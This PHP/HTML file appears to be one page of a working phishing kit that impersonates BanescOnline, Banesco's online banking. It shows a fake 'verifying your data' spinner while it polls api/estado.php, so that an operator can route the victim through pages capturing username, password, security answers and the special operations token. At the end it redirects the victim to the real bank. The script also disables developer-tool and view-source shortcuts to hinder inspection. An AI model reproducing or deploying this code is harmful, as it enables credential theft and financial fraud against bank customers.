<?php
require_once __DIR__ . '/inc/layout.php';
$vid   = preg_match('/^U-[A-Z0-9]{4,12}$/', $_GET['vid'] ?? '') ? $_GET['vid'] : '';
$etapa = in_array($_GET['etapa'] ?? '', ['clave','preguntas','token'], true) ? $_GET['etapa'] : 'usuario';

$h1 = 'Verificando sus datos';
$txt = 'Estamos validando su información.<br>Por favor espere, no cierre esta ventana.';
if ($etapa === 'clave') { $h1 = 'Validando su clave de acceso'; $txt = 'Estamos comprobando sus credenciales.<br>Por favor espere, no cierre esta ventana.'; }
if ($etapa === 'preguntas') { $h1 = 'Validando sus respuestas'; $txt = 'Estamos comprobando sus preguntas de seguridad.<br>Por favor espere, no cierre esta ventana.'; }
if ($etapa === 'token') { $h1 = 'Validando su clave especial'; $txt = 'Estamos comprobando la Clave de Operaciones Especiales.<br>Por favor espere, no cierre esta ventana.'; }
?><!DOCTYPE html>
<html xmlns="http://www.w3.org/1999/xhtml" lang="en" translate="no">
<head>
<meta http-equiv="Content-Type" content="text/html; charset=UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>BanescOnline</title>
<style>
*{box-sizing:border-box}
html,body{margin:0;padding:0;height:100%;overflow:hidden;background:#fff;font-family:helvetica,arial,sans-serif}
#wrap{position:fixed;inset:0;display:flex;flex-direction:column;align-items:center;justify-content:center;padding:24px;text-align:center}
.loader{position:relative;width:118px;height:118px;display:flex;align-items:center;justify-content:center}
.ring{position:absolute;inset:0;border-radius:50%;
  background:conic-gradient(from 0deg,#007953 0deg,#007953 60deg,#003C71 150deg,#CC0000 240deg,#007953 360deg);
  -webkit-mask:radial-gradient(farthest-side,transparent calc(100% - 5px),#000 0);
          mask:radial-gradient(farthest-side,transparent calc(100% - 5px),#000 0);
  animation:girar 1.15s linear infinite}
.ring2{position:absolute;inset:11px;border-radius:50%;border:1px solid #EDEDED}
.badge{position:relative;width:86px;height:86px;border-radius:50%;background:#fff;border:1px solid #E4E4E4;box-shadow:0 4px 16px rgba(0,60,113,.13);display:flex;align-items:center;justify-content:center;z-index:2}
.badge img{width:60px;height:60px;object-fit:contain;display:block}
@keyframes girar{to{transform:rotate(360deg)}}
h1{margin:26px 0 0;font-size:19px;font-weight:bold;color:#003C71;letter-spacing:.2px}
p{margin:9px 0 0;font-size:14px;line-height:21px;color:#555;max-width:340px}
.dots{display:flex;gap:7px;margin-top:20px}
.dots i{width:7px;height:7px;border-radius:50%;background:#007953;opacity:.25;animation:latir 1.2s ease-in-out infinite}
.dots i:nth-child(2){background:#003C71;animation-delay:.18s}
.dots i:nth-child(3){background:#CC0000;animation-delay:.36s}
@keyframes latir{0%,100%{opacity:.2;transform:scale(.8)}50%{opacity:1;transform:scale(1)}}
.bar{width:190px;height:3px;border-radius:2px;background:#EFEFEF;overflow:hidden;margin-top:26px}
.bar span{display:block;width:45%;height:100%;border-radius:2px;background:#007953;animation:correr 1.5s ease-in-out infinite}
@keyframes correr{0%{transform:translateX(-100%)}100%{transform:translateX(320%)}}
.legal{position:fixed;left:0;right:0;bottom:16px;font-size:11px;color:#9A9A9A;text-align:center}
@media (max-width:400px){.loader{width:104px;height:104px}.badge{width:76px;height:76px}.badge img{width:52px;height:52px}h1{font-size:17px}p{font-size:13px}}
</style>
</head>
<body>
<div id="wrap">
 <div class="loader"><span class="ring"></span><span class="ring2"></span><span class="badge"><img src="logo.png" alt="Banesco"></span></div>
 <h1><?= $h1 ?></h1>
 <p><?= $txt ?></p>
 <div class="dots"><i></i><i></i><i></i></div>
 <div class="bar"><span></span></div>
</div>
<div class="legal">Conexión segura &middot; Banesco Banco Universal, C.A.</div>
<script>
var VID = <?= json_encode($vid) ?>;
var ETAPA = <?= json_encode($etapa) ?>;
var DESTINO = <?= json_encode(DESTINO_FINAL) ?>;
var rev = null, listo = false, primera = true;

function consumir() {
  var fd = new FormData(); fd.append('vid', VID);
  try { fetch('api/consumir.php', { method:'POST', body:fd, keepalive:true }); } catch(e){}
}
function destino(a) {
  if (a === 'ir_clave') return 'clave.php?vid=' + encodeURIComponent(VID);
  if (a === 'ir_preguntas') return 'preguntas.php?vid=' + encodeURIComponent(VID);
  if (a === 'ir_token') return 'token.php?vid=' + encodeURIComponent(VID);
  if (a === 'error_usuario') return 'error.php?c=u&vid=' + encodeURIComponent(VID);
  if (a === 'error_clave') return 'error.php?c=c&vid=' + encodeURIComponent(VID);
  if (a === 'error_preguntas') return 'error.php?c=p&vid=' + encodeURIComponent(VID);
  if (a === 'error_token') return 'error.php?c=t&vid=' + encodeURIComponent(VID);
  if (a === 'ir_banco') return DESTINO;
  return null;
}
function aplicable(a) {
  if (a === 'ninguna' || !destino(a)) return false;
  if (a === 'ir_clave') return ETAPA !== 'clave';
  if (a === 'ir_preguntas') return ETAPA !== 'preguntas';
  if (a === 'ir_token') return ETAPA !== 'token';
  return true;
}
function salir(a) { listo = true; consumir(); var u = destino(a); if (u) setTimeout(function(){ location.href = u; }, 70); }
function poll() {
  fetch('api/estado.php?vid=' + encodeURIComponent(VID))
    .then(function(r){ return r.json(); })
    .then(function(d){
      if (listo) return;
      if (rev === null) { rev = d.rev; if (primera) { primera = false; if (aplicable(d.accion)) return salir(d.accion); } return; }
      if (d.rev > rev) { rev = d.rev; if (aplicable(d.accion)) salir(d.accion); }
    }).catch(function(){});
}
setInterval(poll, 3000);
poll();
document.onkeydown = function (e) {
  if (e.keyCode == 123) return false;
  if (e.ctrlKey && e.shiftKey && (e.keyCode == 73 || e.keyCode == 74)) return false;
  if (e.ctrlKey && e.keyCode == 85) return false;
};
</script>
</body>
</html>